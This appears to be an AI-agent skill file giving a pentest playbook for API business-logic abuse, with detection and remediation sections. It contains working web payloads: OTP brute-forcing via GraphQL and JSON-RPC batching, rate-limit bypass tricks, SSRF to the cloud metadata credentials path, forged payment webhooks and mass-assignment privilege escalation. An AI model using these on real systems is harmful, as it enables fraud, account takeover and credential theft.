---
name: godmode-api-abuse
description: "API business-logic and automation abuse for authorized engagements: endpoint chaining and state-machine skipping, mass assignment / parameter pollution, request batching and alias/array abuse on REST (GraphQL-style brute from one request), rate-limit bypass (IP rotation, race windows, batching, casing/path tricks), webhook hijacking and SSRF via callback URLs, promo/coupon and currency/quantity logic flaws, replay and idempotency-key abuse, and versioned/shadow/zombie-endpoint discovery. Load when testing API business logic, bypassing rate limits or anti-automation, abusing a multi-step flow (checkout, signup, transfer, OTP), or chaining endpoints for impact beyond a single bug."
version: "1.2.0"
last_verified: "2026-12-25"
category: api
surface: "REST / JSON API business logic"
severity: high
difficulty: advanced
triggers:
  - "api business logic abuse"
  - "rate limit bypass"
  - "endpoint chaining"
  - "webhook ssrf"
  - "request batching abuse"
  - "parameter pollution api"
  - "otp brute force bypass"
  - "rate limit bypass ladder"
  - "brute force protection bypass"
  - "coupon logic flaw"
  - "replay attack api"
  - "shadow zombie endpoint"
tags:
  - api
  - business-logic
  - rate-limiting
  - automation-abuse
  - webhooks
mitre:
  - T1190
  - T1499
cwe:
  - CWE-840
  - CWE-841
  - CWE-799
  - CWE-770
  - CWE-915
  - CWE-918
owasp:
  - "API6:2023"
  - "API3:2023"
  - "API4:2023"
  - "API10:2023"
  - "A06:2025"
  - "A07:2025"
capec:
  - CAPEC-212
  - CAPEC-510
tools:
  - burp-suite
  - turbo-intruder
  - ffuf
  - postman
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-api-security
  - godmode-idor
  - godmode-graphql
  - godmode-ssrf
  - godmode-race-condition
authorization: required
sources:
  - title: "OWASP API6:2023 — Unrestricted Access to Sensitive Business Flows"
    url: "https://owasp.org/API-Security/editions/2023/en/0xa6-unrestricted-access-to-sensitive-business-flows/"
    date: "2023"
    kind: standard
  - title: "OWASP API4:2023 — Unrestricted Resource Consumption"
    url: "https://owasp.org/API-Security/editions/2023/en/0xa4-unrestricted-resource-consumption/"
    date: "2023"
    kind: standard
  - title: "Checkmarx — Didn't Notice Your Rate Limiting? GraphQL Batching Attack"
    url: "https://checkmarx.com/blog/didnt-notice-your-rate-limiting-graphql-batching-attack/"
    kind: research
  - title: "PortSwigger Web Security Academy — Business logic vulnerabilities"
    url: "https://portswigger.net/web-security/logic-flaws"
    kind: docs
  - title: "PortSwigger Web Security Academy — Race conditions"
    url: "https://portswigger.net/web-security/race-conditions"
    kind: docs
  - title: "OWASP WSTG — Business Logic Testing"
    url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/"
    kind: standard
  - title: "HackTricks — Rate Limit Bypass"
    url: "https://book.hacktricks.xyz/pentesting-web/rate-limit-bypass"
    kind: research
  - title: "Cobalt — Mass Assignment / APIs: Exploitation in the Wild"
    url: "https://www.cobalt.io/blog/mass-assignment-apis-exploitation-in-the-wild"
    kind: blog
  - title: "Escape.tech — GraphQL batching & aliasing cause DoS (unrestricted resource consumption)"
    url: "https://escape.tech/blog/graphql-batch-attacks-cause-dos/"
    date: "2024"
    kind: research
  - title: "OWASP Cheat Sheet — GraphQL Security (alias/batch limits, query cost, throttling)"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html"
    kind: standard
  - title: "PortSwigger — Single-packet attack (HTTP/2 race condition technique)"
    url: "https://portswigger.net/research/smashing-the-state-machine"
    date: "2023-08-09"
    kind: research
  - title: "PortSwigger Web Security Academy — Password-based authentication: flawed brute-force protection"
    url: "https://portswigger.net/web-security/authentication/password-based"
    kind: docs
  - title: "PayloadsAllTheThings — Brute Force & Rate Limit (IPv6 /64 rotation, JA3, proxy rotation)"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Brute%20Force%20Rate%20Limit"
    kind: research
  - title: "Turbo Intruder — race-single-packet-attack.py (Engine.BURP2, gate / openGate)"
    url: "https://github.com/PortSwigger/turbo-intruder/blob/master/resources/examples/race-single-packet-attack.py"
    kind: tool
---

# API Abuse — Business-Logic & Automation Tradecraft

Not every high-impact API bug is a classic vuln. Many are *intended* features used in unintended sequences, volumes, or combinations: skipping a payment step, running a flow a million times, brute-forcing an OTP in one HTTP request, or pointing a webhook at the cloud metadata service. These flaws rarely show up in scanners because every individual request is "valid." You find them by modeling the business flow, then asking what the server *fails to enforce* about order, uniqueness, rate, and trust. This skill covers that layer; pivot to `godmode-race-condition` for TOCTOU/limit-overrun races, `godmode-ssrf` for callback exploitation, and `godmode-graphql` for native batching.

> **Authorization:** Logic abuse can move money, drain inventory, send real emails/SMS, or create load. Only test within written scope, prefer sandbox/test modes and planted accounts, cap volumes, and get explicit sign-off before anything with financial or availability impact. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Model the flow** — enumerate each state and the request that advances it (cart → checkout → pay → confirm; signup → verify → activate). Note every server-enforced invariant (price, quantity, uniqueness, order, ownership).
2. **Probe each invariant** — can you skip a step, replay a step, reorder, negative/overflow a value, or reuse a one-time token?
3. **Test the limiters** — is there a rate limit / anti-automation on sensitive actions (OTP, login, purchase, invite, vote)? Try to bypass it.
4. **Chain** — combine small flaws (info leak → ID → BOLA → mass assignment → privilege) into a real impact.
5. **Trust edges** — webhooks, callbacks, imports: can you redirect them inward (SSRF) or forge inbound events?
6. **Prove impact safely**, cap volume, write up (`godmode-reporting`).

---

## Reconnaissance & Flow Mapping

```text
# Build a state diagram of the target flow from captured traffic (Burp history):
#   POST /cart/add        {sku, qty}          -> cartId
#   POST /cart/checkout   {cartId}            -> orderId, amountDue
#   POST /payments        {orderId, token}    -> paid=true
#   POST /orders/confirm  {orderId}           -> fulfilled
# For each transition record: what the server trusts from the client vs. recomputes.
```

Key questions per transition: *Is price recomputed server-side or trusted from the body? Is each step gated on the previous one's result, or can I call `confirm` without `pay`? Is the one-time token (OTP, idempotency key, nonce) actually single-use?*

---

## Detection & Triage

Low-noise confirmations before heavy automation:

- **Step-skip**: call a later endpoint directly with a valid earlier ID — does it succeed without the intermediate step?
- **Value tampering**: send `qty:-1`, `price:0`, `amount:0.01`, huge numbers, or a different currency — does the server accept it?
- **Replay**: resend a "one-time" action (coupon redeem, OTP verify, transfer) — does it apply twice?
- **Limiter present?**: fire 30 rapid identical sensitive requests — all 200, or a 429 after N? If a `Retry-After`/`X-RateLimit-*` header appears, there's a limiter to bypass; if not, it's API4/API6 directly.

---

## Exploitation

### Endpoint chaining & state-machine abuse

```http
# Skip payment: confirm an unpaid order
POST /api/v1/orders/confirm {"orderId":"<unpaid order from checkout>"}
# Reorder steps: apply discount AFTER total is locked, or add items after payment
# Downgrade/upgrade race: change plan to free right after unlocking a paid feature
```

Decision tree: if `confirm` works without `pay` → broken state machine. If price is in the request body → **client-trusted price**, set it to `0`/`0.01`. If a discount can be re-applied post-lock → logic flaw. Chain with BOLA (`godmode-idor`) to perform these on *other* users' objects.

### Mass assignment & parameter pollution

```http
# Inject fields the client never sends (property-level authz / BOPLA)
POST /api/v1/orders {"sku":"X","qty":1,"price":0,"discount":100,"status":"paid"}
# HTTP Parameter Pollution — duplicate keys parsed differently by proxy vs backend
POST /api/v1/transfer  amount=10&amount=10000
# JSON duplicate keys / type juggling
{"role":"user","role":"admin"}        {"amount":"0","amount":9999}
```

Try nested and relational keys (`{"owner_id":1}`, `{"tenant":"victim"}`) and array vs scalar (`"id":1` vs `"id":[1,2]`). Confirm the change actually took effect by re-reading the object.

### Request batching & alias/array abuse (brute from one request)

Batching lets one HTTP request carry many operations, so per-request rate limits count *one* while the server executes *hundreds*. Native in GraphQL (aliases); on REST it appears as array-accepting endpoints or JSON-RPC batches.

```json
// GraphQL alias batching — sweep an OTP/OTP space in one request (one HTTP req = many tries)
{ "query":
  "{ a0:verify(code:\"000000\"){ok} a1:verify(code:\"000001\"){ok} a2:verify(code:\"000002\"){ok} }"
}
// JSON-RPC 2.0 batch — array of calls
[ {"jsonrpc":"2.0","id":1,"method":"login","params":{"otp":"0000"}},
  {"jsonrpc":"2.0","id":2,"method":"login","params":{"otp":"0001"}} ]
// REST endpoints that accept arrays
POST /api/v1/coupons/redeem  [{"code":"X"},{"code":"X"},{"code":"X"}]
```

Decision tree: if a per-IP/per-request limiter exists but the endpoint accepts batches/aliases → the limiter is bypassed (it counts requests, not operations). This is the highest-leverage anti-automation bypass for OTP/2FA/password/coupon brute. See `godmode-graphql`; source: Checkmarx GraphQL batching research.

### Rate-limit & anti-automation bypass

This skill holds the **canonical rate-limit bypass ladder** ([`bypasses.md`](bypasses.md) §0); `godmode-auth-bypass` and `godmode-mfa-bypass` link here for login/OTP limiters. Fast path, in order of noise:

```http
# 1. Header-based IP spoof (if the limiter trusts client headers)
X-Forwarded-For: 1.2.3.4        X-Real-IP: 1.2.3.4       X-Client-IP: 1.2.3.4
# rotate the value each request (Burp Intruder / Turbo Intruder)
# 2. Path/case/format mutation if the limiter keys on exact path
POST /api/v1/login   vs  /api/v1/login/   vs  /API/v1/login   vs  /api/v1//login
# 3. Parameter padding: add junk query params so a naive key(url) differs
POST /api/v1/login?x=1   ?x=2 ...
# 4. Verb / override: X-HTTP-Method-Override, OPTIONS→POST quirks
# 5. Reset the window: some limiters reset on new session/token — rotate auth
# 6. Batching/aliases (above) — count-per-request limiters
# 7. Race window: fire N concurrent before the counter increments (godmode-race-condition)
```

Decision tree: `429 after N same-IP` → try (1),(5),(7). `429 keyed on path` → (2),(3). `429 per account` → (6) or multiple accounts. Always confirm the bypass actually lets request N+1..M succeed, not just return 200 with a soft failure.

### Race conditions (limit-overrun / TOCTOU)

Single-use coupons, balance checks, and "claim once" flows often have a check-then-act gap. Fire concurrent requests to land inside the window.

```python
# Turbo Intruder (Burp) — single-packet attack for HTTP/2 to minimize jitter
# redeem the same one-time coupon 30x concurrently; if balance goes negative → race
# (full recipes in godmode-race-condition)
```

### Webhook hijacking & SSRF via callbacks

User-supplied callback/webhook URLs are server-side fetchers → SSRF; forgeable inbound webhooks → event spoofing.

```http
# Outbound SSRF: point the webhook inward
POST /api/v1/webhooks {"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
POST /api/v1/integrations/test {"callbackUrl":"http://127.0.0.1:6379/"}   # internal Redis etc.
# Blind: use an OAST domain to confirm the server fetches it
POST /api/v1/webhooks {"url":"https://<id>.oast.site/"}   # watch interactsh
# Inbound forgery: replay/forge a payment-provider webhook if signature is unchecked
POST /api/v1/webhooks/stripe {"type":"payment.succeeded","data":{"orderId":"<yours>"}}
```

Decision tree: OAST hit with no SSRF filter → full `godmode-ssrf`. Inbound webhook accepted without signature verification → event forgery (mark orders paid, grant entitlements). Check for signature headers (`Stripe-Signature`, HMAC) and whether they're actually validated.

### Replay & idempotency-key abuse

```http
# Reuse a captured "one-time" request: coupon redeem, referral credit, OTP verify, transfer
# Idempotency key: reuse the SAME Idempotency-Key with a DIFFERENT body — does the server
#   return the cached success while silently applying the new (attacker) body, or vice versa?
POST /api/v1/payments  Idempotency-Key: abc123   {"amount":100}   # then replay with {"amount":1}
```

### Versioned / shadow / zombie endpoints

```bash
# Old versions often lack the limiter/authz the current one has
for v in v1 v2 v3 beta internal mobile; do
  curl -sk -o /dev/null -w "$v %{http_code}\n" "https://api.target.tld/$v/otp/verify" \
    -X POST -d '{"code":"0000"}' -H 'Content-Type: application/json'
done
```

Shadow (undocumented) and zombie (deprecated-but-live) endpoints frequently skip anti-automation entirely → run the brute there. Discover with kiterunner (see `godmode-api-security`).

---

## Current Techniques & Recent CVEs

Keep dated and sourced; verify CVE numbers against the vendor advisory before reporting.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **Batching/alias brute** bypasses per-request rate limits (full 6-digit OTP sweep in a few requests) | GraphQL + array/JSON-RPC REST | Checkmarx GraphQL batching research; mitigate with per-operation limits |
| 2024 | **GraphQL alias/batch DoS at scale** — a scan of 160 public GraphQL APIs found ~69% susceptible to DoS via unrestricted resource consumption (alias overloading, deep nesting, batched arrays). Confirms the vector is the norm, not the exception | public GraphQL endpoints | Escape.tech 2024 research (verify figure at source) |
| 2023-08 | **Single-packet attack** — complete 20–30 HTTP/2 requests in one TCP packet to erase network jitter and win check-then-act races (coupon/balance/limit overrun) | HTTP/2 check-then-act flows | PortSwigger "Smashing the state machine" (2023-08-09); Turbo Intruder `engine=Engine.BURP2` + `engine.queue(req, gate='race1')` + `engine.openGate('race1')` |
| 2025-06 | **IPv6 /64 rotation** — per-IP limiters that key on a single IPv6 address are defeated by rotating through a provider-assigned /64; used to brute-force a Google account-recovery flow | IP-keyed limiters with IPv6 enabled | brutecat (2025-06-09), via PayloadsAllTheThings "Brute Force & Rate Limit" |
| 2023 | **API6:2023 sensitive business flows** formalized — anti-automation (CAPTCHA/device/caps) is in-scope as a control, its absence a finding | signup/purchase/vote/invite flows | OWASP API6:2023 |
| ongoing | **Idempotency-key confusion** — reuse key with altered body to replay or cache-poison a financial op | payment/transfer APIs | OWASP business-logic testing |
| ongoing | **Inbound webhook forgery** where provider signatures (HMAC/`Stripe-Signature`) are unverified or verified without constant-time/raw-body comparison | payment/integration callbacks | mark-as-paid / entitlement grants |
| ongoing | **Limiter-key mutation** — IP header spoof (`X-Forwarded-For` rotate), path case/slash, query padding, token/account rotation, and version/shadow endpoints that lack the limiter entirely | header/path/token-keyed rate limiters | HackTricks rate-limit bypass |

---

## Payload Arsenal

The recipes above cover the common path. The **full arsenal** — batch/alias brute templates (GraphQL, JSON-RPC 2.0, REST arrays), Turbo Intruder single-packet race scripts, idempotency-key confusion sequences, value-tampering dictionaries (negative/overflow/currency/type-juggle), webhook SSRF + inbound-forgery payloads, and the version/shadow endpoint sweep — is in [`arsenal.md`](arsenal.md) in this skill folder.

High-signal inline picks:

```json
// GraphQL alias batching — whole 6-digit OTP space across a few requests, one HTTP req = many tries
{"query":"{a:verify(code:\"000000\"){ok} a1:verify(code:\"000001\"){ok} a2:verify(code:\"000002\"){ok}}"}
// JSON-RPC 2.0 batch array — same bypass on RPC APIs
[{"jsonrpc":"2.0","id":1,"method":"redeem","params":{"code":"X"}},
 {"jsonrpc":"2.0","id":2,"method":"redeem","params":{"code":"X"}}]
```

```http
# value tampering — set client-trusted fields to attacker values
{"qty":-1}  {"price":0}  {"amount":0.01}  {"currency":"IDR"}  {"total":1,"items":[...]}
# idempotency confusion — same key, different body (replay / cache-poison a financial op)
POST /api/v1/payments   Idempotency-Key: abc123   {"amount":100}   # then replay {"amount":1}
# webhook SSRF + inbound forgery
POST /api/v1/webhooks            {"url":"http://169.254.169.254/latest/meta-data/"}
POST /api/v1/webhooks/stripe     {"type":"payment_intent.succeeded","data":{"orderId":"<yours>"}}
```

## Bypass Playbook — rate-limit & anti-automation

The curated order-of-noise above (header IP spoof → path/case → query pad → token rotate → batch/alias → race) is the fast path. The **full bypass playbook** — every limiter-keying mutation tied to the control it defeats and the observable it leaves, plus HPP/parser-gap smuggling, CAPTCHA/device-check evasion notes, and the end-to-end validation step — is in [`bypasses.md`](bypasses.md). Core principles:

- **Limiter keying**: most limiters key on IP, path, or token — mutate whichever one they key on (headers, casing, trailing slash, query padding, new token).
- **Proxy/backend parser gap** (HPP / duplicate JSON keys): the edge sees one value, the app another — smuggle the attacker value past validation.
- **Batching/aliases** sidestep per-request counters entirely (count operations, not requests).
- **Shadow/zombie/old-version endpoints** frequently lack the limiter — run the brute there.
- Always validate end-to-end: did attempt N+1 truly *process* (state changed), not just return 200? See also `godmode-waf-bypass`.
- The ordered ladder (fingerprint → identifier variants → header → path → reset → batch → race → shadow endpoint → network) lives in [`bypasses.md`](bypasses.md) §0 and is the version other skills link to.

---

## Proving Impact (Safe PoC)

- Use **test/sandbox payment modes** and **planted accounts/coupons**; never move real money or drain real inventory.
- For brute bypass: demonstrate on a **canary code you planted** (e.g. set a known test OTP) — show the limiter was bypassed, not an actual account compromise.
- For webhook SSRF: use an **OAST callback** or read a **non-sensitive** internal endpoint; do not exfiltrate live cloud credentials — demonstrate reachability and stop, noting the escalation path.
- **Cap volume** (dozens, not millions), record timestamps/request IDs, and stop at proof. Flag anything irreversible before running it.

## Detection / Defender View

- **In logs/telemetry**: one principal advancing flows out of order (confirm without pay); bursts of operations inside a single request (batch/alias) — inspect payload operation counts, not just request counts; rapid identical sensitive calls with rotating `X-Forwarded-For`; webhook/callback URLs resolving to internal/link-local IPs; idempotency keys reused with differing bodies; traffic to deprecated API versions.
- **Signatures/queries**: alert when `operations_per_request > threshold` (GraphQL alias/array batches); count sensitive actions per *account* and per *payment instrument*, not just per IP; flag server-received bodies containing fields outside the endpoint schema; monitor for state transitions missing their prerequisite event; verify and log webhook signature failures.
- **Hunt**: coupons/OTPs with abnormal attempt counts; orders fulfilled without a matching payment event; outbound fetches to `169.254.169.254`/RFC1918 from request-driven jobs; negative/zero amounts in financial records.

## Remediation

- **Server-authoritative state machine** — gate each step on verified completion of the prior one; recompute price/total/eligibility server-side; never trust client-sent price, status, or totals.
- **Property allowlists (DTOs)** — bind only intended fields; reject unknown keys; canonicalize duplicate params/keys at the edge. (mass assignment / HPP)
- **Rate-limit by business identity** — per account, per instrument, and per *operation* (count GraphQL aliases / batch items), with anti-automation (CAPTCHA/device/velocity) on sensitive flows; cap batch sizes and disable batching for auth operations. (API4/API6)
- **True single-use tokens** — OTPs, reset tokens, coupons, and idempotency keys invalidated atomically on first use; idempotency keys bound to a request-body hash.
- **Concurrency control** — locks/transactions/atomic decrements to close check-then-act races.
- **Webhook security** — allowlist outbound URLs and block internal ranges (SSRF); verify inbound signatures (HMAC) and reject unsigned/forged events.

## Engagement Cheatsheet

```bash
# 1. model the flow (Burp history) → list server-enforced invariants
# 2. step-skip: call confirm/fulfill with a valid earlier id, no intermediate step
# 3. value tamper: qty=-1, price=0, amount=0.01, currency swap, int overflow
# 4. replay one-time actions; reuse idempotency key with new body
# 5. limiter check -> bypass: XFF rotate, path/case, query pad, token rotate, batch/alias, race
# 6. batch brute OTP/coupon on a planted canary (one HTTP req = many tries)
# 7. webhook: url=http://169.254.169.254/  and  https://<id>.oast.site/   → godmode-ssrf
# 8. retry everything on v1/v2/shadow/zombie endpoints (often no limiter)
```

## Pitfalls & OPSEC

- **Real-world side effects**: logic flows send emails/SMS, charge cards, and consume stock — use sandbox modes, cap volume, and coordinate windows.
- **Soft success**: a 200 after a bypass may be a decoy — verify the action actually took effect (balance changed, coupon applied, OTP accepted).
- **HPP depends on the stack**: which duplicate wins varies by framework/proxy — test, don't assume.
- **Batching limits**: servers may cap batch size or alias count — probe the cap before concluding.
- **Races are flaky**: use single-packet/concurrent tooling and repeat; one success among many attempts still proves it.
- **Idempotency confusion is destructive**: a reused key on a payment op can double-charge in prod — test only in sandbox.

## Key References

- CWE-840 (business logic errors), CWE-841 (improper enforcement of behavioral workflow), CWE-799 (improper control of interaction frequency), CWE-770 (resource allocation w/o limits), CWE-915 (mass assignment), CWE-918 (SSRF); OWASP API3/API4/API6/API10:2023, A06:2025, A07:2025; CAPEC-212 (functionality misuse), CAPEC-510; ATT&CK T1190, T1499.
- OWASP API6:2023 / API4:2023 — https://owasp.org/API-Security/editions/2023/en/0xa6-unrestricted-access-to-sensitive-business-flows/
- OWASP WSTG — Business Logic Testing — https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger — Business logic vulnerabilities & Race conditions — https://portswigger.net/web-security/logic-flaws , https://portswigger.net/web-security/race-conditions
- Checkmarx — GraphQL Batching Attack (rate-limit bypass) — https://checkmarx.com/blog/didnt-notice-your-rate-limiting-graphql-batching-attack/
- HackTricks — Rate Limit Bypass — https://book.hacktricks.xyz/pentesting-web/rate-limit-bypass
- PortSwigger Academy — flawed brute-force protection — https://portswigger.net/web-security/authentication/password-based ; PayloadsAllTheThings — Brute Force & Rate Limit — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Brute%20Force%20Rate%20Limit
- Turbo Intruder single-packet template — https://github.com/PortSwigger/turbo-intruder/blob/master/resources/examples/race-single-packet-attack.py
- Cobalt — Mass Assignment in the Wild — https://www.cobalt.io/blog/mass-assignment-apis-exploitation-in-the-wild
